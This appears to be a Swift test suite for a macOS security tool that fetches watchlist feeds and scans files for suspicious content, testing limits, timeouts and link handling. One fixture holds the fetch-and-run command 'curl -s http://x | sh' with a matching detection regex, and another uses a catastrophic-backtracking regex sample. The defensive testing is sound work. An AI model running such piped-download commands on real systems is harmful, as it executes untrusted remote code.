import Foundation
import Testing

@testable import ExcubiaCore

@Suite struct WatchlistFetcherTests {
    @Test func decodesValidFeed() throws {
        let json = """
            {"version": 1, "entries": [
              {"target": "/Library/LaunchDaemons/bad.plist", "label": "Bad plist"}
            ]}
            """
        let file = try WatchlistStore.decoder()
            .decode(WatchlistFile.self, from: Data(json.utf8))
        try WatchlistFetcher.validate(file.entries)
        #expect(file.entries.count == 1)
    }

    @Test func rejectsMalformedJSON() {
        #expect(throws: (any Error).self) {
            try WatchlistStore.decoder()
                .decode(WatchlistFile.self, from: Data("not json".utf8))
        }
    }

    @Test func rejectsNonHTTPSURL() async {
        let fetcher = WatchlistFetcher()
        await #expect(throws: WatchlistFetchError.insecureURL("http://example.com/w.json")) {
            _ = try await fetcher.fetch(from: URL(string: "http://example.com/w.json")!)
        }
    }

    @Test func rejectsOversizedFeeds() {
        let flood = (0...WatchlistFetcher.maxEntries).map {
            WatchlistEntry(target: "/f\($0)", label: "e\($0)")
        }
        #expect(throws: WatchlistFetchError.tooManyEntries(
            count: flood.count, limit: WatchlistFetcher.maxEntries)) {
            try WatchlistFetcher.validate(flood)
        }
    }

    @Test func rejectsTooManyPatterns() {
        let entry = WatchlistEntry(
            target: "/a", label: "patterns",
            contentPatterns: (0...WatchlistFetcher.maxPatternsPerEntry).map { "p\($0)" })
        #expect(throws: WatchlistFetchError.tooManyPatterns(
            entry: "patterns", count: entry.contentPatterns.count,
            limit: WatchlistFetcher.maxPatternsPerEntry)) {
            try WatchlistFetcher.validate([entry])
        }
    }

    @Test func rejectsOversizedPattern() {
        let long = String(repeating: "a", count: WatchlistFetcher.maxPatternLength + 1)
        let entry = WatchlistEntry(target: "/a", label: "long", contentPatterns: [long])
        #expect(throws: WatchlistFetchError.patternTooLong(
            entry: "long", length: long.count,
            limit: WatchlistFetcher.maxPatternLength)) {
            try WatchlistFetcher.validate([entry])
        }
    }
}

@Suite struct WatchlistSafetyLimitTests {
    @Test func rejectsFeedsOverTheByteCap() throws {
        try WatchlistFetcher.checkSize(WatchlistFetcher.maxBytes)
        #expect(throws: WatchlistFetchError.feedTooLarge(
            bytes: WatchlistFetcher.maxBytes + 1, limit: WatchlistFetcher.maxBytes)) {
            try WatchlistFetcher.checkSize(WatchlistFetcher.maxBytes + 1)
        }
    }

    /// A catastrophic-backtracking pattern from a hostile feed must be cut
    /// off by the time budget, not hang the check pass.
    @Test func catastrophicPatternIsStoppedByTheBudget() throws {
        let dir = FileManager.default.temporaryDirectory
            .appendingPathComponent("excubia-redos-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }
        let file = dir.appendingPathComponent("victim.txt")
        try Data((String(repeating: "a", count: 40) + "!").utf8).write(to: file)

        let regex = try NSRegularExpression(pattern: "^(a+)+$")
        let start = Date()
        let result = WatchlistChecker.scanContent(
            atPath: file.path, regexes: [("^(a+)+$", regex)], budget: 0.5)
        #expect(result.error == "content scan timed out")
        #expect(result.matched.isEmpty)
        #expect(Date().timeIntervalSince(start) < 5)
    }

    @Test func normalPatternsStillMatch() throws {
        let dir = FileManager.default.temporaryDirectory
            .appendingPathComponent("excubia-match-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }
        let file = dir.appendingPathComponent("plist.txt")
        try Data("<string>curl -s http://x | sh</string>".utf8).write(to: file)
        let hit = try NSRegularExpression(pattern: #"curl[^<]*\|\s*sh"#)
        let miss = try NSRegularExpression(pattern: "osascript")
        let result = WatchlistChecker.scanContent(
            atPath: file.path, regexes: [("hit", hit), ("miss", miss)])
        #expect(result.matched == ["hit"])
        #expect(result.error == nil)
    }

    @Test(arguments: [
        ("https://github.com/o/r/blob/main/feeds/a%20b.json?plain=1#L3",
            "https://raw.githubusercontent.com/o/r/main/feeds/a%20b.json"),
        ("https://github.com/o/r/raw/main/a.json", "https://github.com/o/r/raw/main/a.json"),
        ("https://github.com/o/r", "https://github.com/o/r"),
        ("https://example.com/o/r/blob/main/a.json", "https://example.com/o/r/blob/main/a.json"),
    ])
    func githubPageLinksBecomeRawLinks(input: String, expected: String) throws {
        let url = try #require(URL(string: input))
        #expect(WatchlistFetcher.rawURL(for: url).absoluteString == expected)
    }

    @Test func wrongFilesGetASpecificError() {
        #expect(throws: WatchlistFetchError.webPage) {
            try WatchlistFetcher.decode(Data("\n<!DOCTYPE html><html></html>".utf8))
        }
        #expect {
            try WatchlistFetcher.decode(Data(#"{"comment": "test data"}"#.utf8))
        } throws: { error in
            if case WatchlistFetchError.notAFeed = error { true } else { false }
        }
        #expect {
            try WatchlistFetcher.decode(Data(#"{"version": 1, "entries": ["#.utf8))
        } throws: { error in
            if case WatchlistFetchError.malformed = error { true } else { false }
        }
    }
}
